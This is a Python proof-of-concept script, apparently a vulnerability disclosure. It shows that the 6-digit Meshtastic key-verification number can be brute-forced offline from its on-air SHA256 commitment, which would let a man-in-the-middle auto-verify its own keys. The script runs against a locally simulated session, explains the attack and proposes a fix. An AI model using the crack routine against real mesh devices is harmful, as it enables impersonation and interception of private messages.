#!/usr/bin/env python3
"""
V3 PoC — Meshtastic key-verification "security number" (SAS) is offline-recoverable.

Verified against firmware v2.8.0, src/modules/KeyVerificationModule.cpp:
    currentSecurityNumber = entropy % 999999 + 1          # ~20 bits (6 digits)
    # hash1 (lines ~261-268):
    hash1 = SHA256( securityNumber(u32 LE)
                  ‖ nonce(u64 LE)
                  ‖ remoteNode(u32 LE)
                  ‖ ourNode(u32 LE)
                  ‖ senderKey(32) ‖ ourPubkey(32) )
    # hash2 (lines ~271-274) — this is what goes ON THE MESH:
    hash2 = SHA256( nonce(u64 LE) ‖ hash1 )

The Crypto library hashes raw memory, so every integer is little-endian.

Every input to hash1 is public to a remote party EXCEPT the 6-digit number:
nonce is in the same message; node numbers and both public keys are in NodeInfo.
There is no KDF stretching. So anyone who captures hash2 off the air recovers
the number by brute force over the ~10^6 space in well under a second, then
answers processSecurityNumber() correctly with no human and no screen — a MITM
that is the responder on each leg cements IS_KEY_MANUALLY_VERIFIED for its own
keys on both victims.

The 2.8 hardening only swapped random() for the hardware RNG (unpredictable
number); it does not enlarge the 20-bit space, so this is unaffected.

Fix: derive the number from the DH shared secret (SHA256 of the X25519 result)
so a MITM with different keys per leg can't produce matching values; KDF-stretch
it; and compare it over a truly independent channel.

Usage:  python3 sas_bruteforce.py
"""
import hashlib
import os
import struct
import time
import random


def hash1(number, nonce, remote, ours, sender_key, our_pubkey):
    h = hashlib.sha256()
    h.update(struct.pack("<I", number))   # currentSecurityNumber (u32 LE)
    h.update(struct.pack("<Q", nonce))    # currentNonce          (u64 LE)
    h.update(struct.pack("<I", remote))   # currentRemoteNode     (u32 LE)
    h.update(struct.pack("<I", ours))     # ourNodeNum            (u32 LE)
    h.update(sender_key)                   # 32 B
    h.update(our_pubkey)                   # 32 B
    return h.digest()


def hash2(nonce, h1):
    h = hashlib.sha256()
    h.update(struct.pack("<Q", nonce))    # currentNonce (u64 LE)
    h.update(h1)
    return h.digest()


def crack(H2, nonce, remote, ours, sender_key, our_pubkey):
    """Recover the 6-digit number from the on-mesh hash2 + public inputs."""
    for n in range(1, 1_000_000):
        if hash2(nonce, hash1(n, nonce, remote, ours, sender_key, our_pubkey)) == H2:
            return n, n
    return None, 999_999


def main():
    # A random verification session. In the MITM-relay scenario the responder
    # (who picks the number and emits hash2) is the attacker itself.
    number = random.randint(1, 999_999)          # secret 6-digit SAS number
    nonce = random.getrandbits(64)
    remote = random.getrandbits(32)
    ours = random.getrandbits(32)
    sender_key = os.urandom(32)
    our_pubkey = os.urandom(32)

    H2 = hash2(nonce, hash1(number, nonce, remote, ours, sender_key, our_pubkey))

    print(f"secret number (hidden):   {number:06d}")
    print(f"hash2 on the mesh:        {H2.hex()}")
    print("public to any observer:   nonce, both node nums, both pubkeys\n")

    t0 = time.time()
    found, tries = crack(H2, nonce, remote, ours, sender_key, our_pubkey)
    dt = time.time() - t0

    if found == number:
        print(f"recovered by brute force: {found:06d}  in {dt:.3f} s  ({tries} tries)")
        print("MATCH -> the commitment reveals the number; a MITM auto-verifies, no human")
    else:
        print("FAILED to recover (unexpected)")
        raise SystemExit(1)


if __name__ == "__main__":
    main()
